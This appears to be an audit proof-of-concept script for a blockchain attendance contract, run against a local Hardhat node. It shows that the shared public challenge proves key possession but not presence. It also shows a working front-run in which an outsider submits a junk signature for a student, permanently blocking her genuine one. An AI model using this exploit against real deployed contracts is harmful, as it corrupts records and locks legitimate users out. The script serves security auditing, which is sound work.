"""Findings 1/2/14 — what the signed challenge actually proves.

The spec says signing the challenge confirms "هویت و حضور فیزیکی در کلاس".
It confirms identity (each student signs with their own key, so handing the
challenge to someone else does NOT let them sign in your place). It does not
confirm presence at all:

  * challenge = keccak(sessionId || nonce) is one value shared by every selected
    student and is published in the SessionStarted event, so it is world-readable
    the moment the session opens. Nothing about it is per-student or secret.
  * therefore signing it proves only key possession, which can happen from
    anywhere, at any time while the session is open, by anyone holding the key.
  * because it carries no student binding, the on-chain submitResponse (which has
    no onlyCoordinator and does no ecrecover) accepts a harvested signature from
    any sender, and a junk-signature front-run permanently locks the real student
    out via AlreadyResponded.

Runs against the live Hardhat node + deployed contract; skips cleanly if down.
"""
from __future__ import annotations

import json
import sys
from pathlib import Path

from eth_account import Account
from eth_account.messages import encode_defunct
from web3 import Web3

ROOT = Path(__file__).resolve().parents[1]
sys.path.append(str(ROOT / "packages" / "signing"))

RPC = "http://127.0.0.1:8545"
DEPLOYMENT = ROOT / "chain" / "deployment.local.json"
ABI = ROOT / "chain" / "artifacts" / "contracts" / "AttendanceSystem.sol" / "AttendanceSessionRegistry.json"
COORD_KEY = "0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80"
# hardhat account #9 — an unrelated third party, not the coordinator, not a student
OUTSIDER_KEY = "0x2a871d0798f97d79848a013d4936a73bf4cc922c825d33c1cf7073dff6d409c6"


def connect():
    w3 = Web3(Web3.HTTPProvider(RPC))
    if not w3.is_connected():
        raise SystemExit("SKIP: no Hardhat node on :8545")
    if not DEPLOYMENT.exists() or not ABI.exists():
        raise SystemExit("SKIP: contract not deployed (missing deployment.local.json / artifact)")
    addr = json.loads(DEPLOYMENT.read_text())["address"]
    abi = json.loads(ABI.read_text())["abi"]
    c = w3.eth.contract(address=Web3.to_checksum_address(addr), abi=abi)
    if w3.eth.get_code(c.address) in (b"", b"0x"):
        raise SystemExit("SKIP: no code at the deployed address — redeploy the contract")
    return w3, c


def send(w3, fn, key):
    acct = Account.from_key(key)
    tx = fn.build_transaction({
        "from": acct.address,
        "nonce": w3.eth.get_transaction_count(acct.address),
        "gas": 3_000_000,
        "gasPrice": w3.eth.gas_price,
    })
    signed = w3.eth.account.sign_transaction(tx, key)
    raw = getattr(signed, "raw_transaction", None) or signed.rawTransaction
    h = w3.eth.send_raw_transaction(raw)
    return w3.eth.wait_for_transaction_receipt(h)


def main():
    w3, c = connect()
    coord = Account.from_key(COORD_KEY)
    alice, bob = Account.create(), Account.create()

    sid = Web3.keccak(text=f"presence-demo-{w3.eth.block_number}")
    nonce = Web3.keccak(text="nonce")
    send(w3, c.functions.startSession(sid, [alice.address, bob.address], nonce), COORD_KEY)

    view = c.functions.getSession(sid).call()
    challenge = view[1]
    print("== A. the challenge is public and identical for everyone ==")
    print(f"   challenge read straight off-chain by an outsider : 0x{challenge.hex()}")
    print(f"   keccak(sessionId||nonce) recomputed locally      : "
          f"0x{Web3.solidity_keccak(['bytes32', 'bytes32'], [sid, nonce]).hex()}")
    print("   -> no per-student component, no secret, readable before anyone attends\n")

    print("== B. passing the challenge around does NOT let you sign for someone else ==")
    msg = encode_defunct(hexstr="0x" + challenge.hex())
    alice_sig = Account.sign_message(msg, alice.key).signature
    bob_sig = Account.sign_message(msg, bob.key).signature
    rec_a = Account.recover_message(msg, signature=alice_sig)
    rec_b = Account.recover_message(msg, signature=bob_sig)
    print(f"   alice signs -> recovers to alice : {rec_a == alice.address}")
    print(f"   bob   signs -> recovers to bob   : {rec_b == bob.address}")
    print(f"   bob's signature checked against alice's address : {rec_b == alice.address}")
    print("   -> identity IS protected; the shared challenge is not an impersonation hole\n")

    print("== C. but it proves nothing about presence ==")
    print("   the signature is a pure function of (public challenge, private key):")
    print("   any holder of the key can produce it from anywhere, at any time while")
    print("   the session is open. There is no liveness, locality or deadline check.")
    print(f"   contract enforces a submission deadline? {'no' if 'deadline' not in str(c.abi).lower() else 'yes'}\n")

    print("== D. and the missing student-binding is exploitable on-chain ==")
    outsider = Account.from_key(OUTSIDER_KEY)
    print(f"   outsider {outsider.address[:10]}... is neither coordinator nor a selected student")
    send(w3, c.functions.submitResponse(sid, alice.address, b"\x01" * 65), OUTSIDER_KEY)
    resp = c.functions.getResponse(sid, alice.address).call()
    print(f"   outsider submitted junk 'signature' for alice -> accepted: {resp[0]}")
    print(f"   stored bytes are the junk, not alice's real signature: {resp[1].hex()[:20]}...")
    try:
        send(w3, c.functions.submitResponse(sid, alice.address, alice_sig), COORD_KEY)
        print("   alice's REAL signature afterwards: accepted (unexpected)")
    except Exception as e:
        reason = "AlreadyResponded" if "AlreadyResponded" in str(e) or "revert" in str(e).lower() else str(e)[:60]
        print(f"   alice's REAL signature afterwards: REJECTED ({reason})")
        print("   -> alice is permanently marked present with a forged blob, and can never")
        print("      submit her genuine one. Attendance record corrupted + denial of service.")


if __name__ == "__main__":
    main()
